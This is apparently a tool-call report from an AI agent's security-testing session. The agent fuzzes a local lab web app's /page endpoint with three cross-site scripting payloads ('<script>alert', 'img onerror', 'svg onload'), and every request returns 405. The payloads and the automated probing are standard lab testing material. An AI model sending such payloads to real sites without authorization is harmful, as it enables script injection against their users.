# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpLNz4J6ASwB0weRlpzFwBIBzo
- **Identifier**: post_bypass_test

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    name: '{{params(payload)}}'
fuzztag: true
https: auto
keyword: Failed
max-body-size: 4096
max-requests: 4
method: POST
query: {}
redirect-times: 3
runtime_id: 4b62b1f7-feb5-4863-a9bd-dd47df0c0c3a
timeout: 10
url: http://127.0.0.1:32816/page
variables:
    payload:
        - <img src=x onerror=alert('XSS')>
        - <script>alert('XSS')</script>
        - <svg onload=alert('XSS')>
        - test
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 178,
      "duration_ms": 19,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "Failed",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 53\r\n\r\nname=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 297,
      "request_truncated": false,
      "response": "HTTP/1.0 405 METHOD NOT ALLOWED\r\nContent-Type: text/html; charset=utf-8\r\nAllow: HEAD, OPTIONS, GET\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:42:09 GMT\r\nContent-Length: 178\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e405 Method Not Allowed\u003c/title\u003e\n\u003ch1\u003eMethod Not Allowed\u003c/h1\u003e\n\u003cp\u003eThe method is not allowed for the requested URL.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-255816895.txt",
      "response_preview": "HTTP/1.0 405 METHOD NOT ALLOWED\r\nContent-Type: text/html; charset=utf-8\r\nAllow: HEAD, OPTIONS, GET\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:42:09 GMT\r\nContent-Length: 178\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e405 Method Not Allowed\u003c/title\u003e\n\u003ch1\u003eMethod Not Allowed\u003c/h1\u003e\n\u003cp\u003eThe method is not allowed for the requested URL.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 376,
      "response_truncated": false,
      "status_code": 405,
      "transport_error": null,
      "url": "http://127.0.0.1:32816/page"
    },
    {
      "artifact_error": null,
      "body_size": 178,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "Failed",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 52\r\n\r\nname=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 296,
      "request_truncated": false,
      "response": "HTTP/1.0 405 METHOD NOT ALLOWED\r\nContent-Type: text/html; charset=utf-8\r\nAllow: HEAD, OPTIONS, GET\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:42:09 GMT\r\nContent-Length: 178\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e405 Method Not Allowed\u003c/title\u003e\n\u003ch1\u003eMethod Not Allowed\u003c/h1\u003e\n\u003cp\u003eThe method is not allowed for the requested URL.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1075366782.txt",
      "response_preview": "HTTP/1.0 405 METHOD NOT ALLOWED\r\nContent-Type: text/html; charset=utf-8\r\nAllow: HEAD, OPTIONS, GET\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:42:09 GMT\r\nContent-Length: 178\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e405 Method Not Allowed\u003c/title\u003e\n\u003ch1\u003eMethod Not Allowed\u003c/h1\u003e\n\u003cp\u003eThe method is not allowed for the requested URL.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 376,
      "response_truncated": false,
      "status_code": 405,
      "transport_error": null,
      "url": "http://127.0.0.1:32816/page"
    },
    {
      "artifact_error": null,
      "body_size": 178,
      "duration_ms": 24,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "Failed",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 44\r\n\r\nname=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 288,
      "request_truncated": false,
      "response": "HTTP/1.0 405 METHOD NOT ALLOWED\r\nContent-Type: text/html; charset=utf-8\r\nAllow: HEAD, OPTIONS, GET\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:42:09 GMT\r\nContent-Length: 178\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e405 Method Not Allowed\u003c/title\u003e\n\u003ch1\u003eMethod Not Allowed\u003c/h1\u003e\n\u003cp\u003eThe method is not allowed for the requested URL.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3621410362.txt",
      "response_preview": "HTTP/1.0 405 METHOD NOT ALLOWED\r\nContent-Type: text/html; charset=utf-8\r\nAllow: HEAD, OPTIONS, GET\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:42:09 GMT\r\nContent-Length: 178\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e405 Method Not Allowed\u003c/title\u003e\n\u003ch1\u003eMethod Not Allowed\u003c/h1\u003e\n\u003cp\u003eThe method is not allowed for the requested URL.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 376,
      "response_truncated": false,
      "status_code": 405,
      "transport_error": null,
      "url": "http://127.0.0.1:32816/page"
    },
    {
      "artifact_error": null,
      "body_size": 178,
      "duration_ms": 15,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "Failed",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 9\r\n\r\nname=test",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 252,
      "request_truncated": false,
      "response": "HTTP/1.0 405 METHOD NOT ALLOWED\r\nContent-Type: text/html; charset=utf-8\r\nAllow: HEAD, OPTIONS, GET\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:42:09 GMT\r\nContent-Length: 178\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e405 Method Not Allowed\u003c/title\u003e\n\u003ch1\u003eMethod Not Allowed\u003c/h1\u003e\n\u003cp\u003eThe method is not allowed for the requested URL.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-57517185.txt",
      "response_preview": "HTTP/1.0 405 METHOD NOT ALLOWED\r\nContent-Type: text/html; charset=utf-8\r\nAllow: HEAD, OPTIONS, GET\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:42:09 GMT\r\nContent-Length: 178\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e405 Method Not Allowed\u003c/title\u003e\n\u003ch1\u003eMethod Not Allowed\u003c/h1\u003e\n\u003cp\u003eThe method is not allowed for the requested URL.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 376,
      "response_truncated": false,
      "status_code": 405,
      "transport_error": null,
      "url": "http://127.0.0.1:32816/page"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3780546971.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "405": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=5 ===
[info] [2/4] http://127.0.0.1:32816/page -> status=405, body=178 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:32816/page -> status=405, body=178 bytes, duration=15ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/4] http://127.0.0.1:32816/page -> status=405, body=178 bytes, duration=19ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:32816/page -> status=405, body=178 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3780546971.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[405:4]

--- Request #1 ---
URL: http://127.0.0.1:32816/page
Path: /page
HTTPS: false
Status: 405
Size: 178 bytes
Duration: 19ms
request #1 packet (preview):
POST /page HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-255816895.txt
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:42:09 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

Keyword Match: not found

--- Request #2 ---
URL: http://127.0.0.1:32816/page
Path: /page
HTTPS: false
Status: 405
Size: 178 bytes
Duration: 7ms
request #2 packet (preview):
POST /page HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 52

name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1075366782.txt
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:42:09 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

Keyword Match: not found

--- Request #3 ---
URL: http://127.0.0.1:32816/page
Path: /page
HTTPS: false
Status: 405
Size: 178 bytes
Duration: 24ms
request #3 packet (preview):
POST /page HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3621410362.txt
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:42:09 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

Keyword Match: not found

--- Request #4 ---
URL: http://127.0.0.1:32816/page
Path: /page
HTTPS: false
Status: 405
Size: 178 bytes
Duration: 15ms
request #4 packet (preview):
POST /page HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 9

name=test
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-57517185.txt
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:42:09 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page | 405 | 178 | 19ms | 
2 | /page | 405 | 178 | 7ms | 
3 | /page | 405 | 178 | 24ms | 
4 | /page | 405 | 178 | 15ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[405:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/46_do_http_request_post_bypass_test/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/46_do_http_request_post_bypass_test/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/46_do_http_request_post_bypass_test/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/46_do_http_request_post_bypass_test/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/46_do_http_request_post_bypass_test/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/46_do_http_request_post_bypass_test/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/46_do_http_request_post_bypass_test/manifest.json)
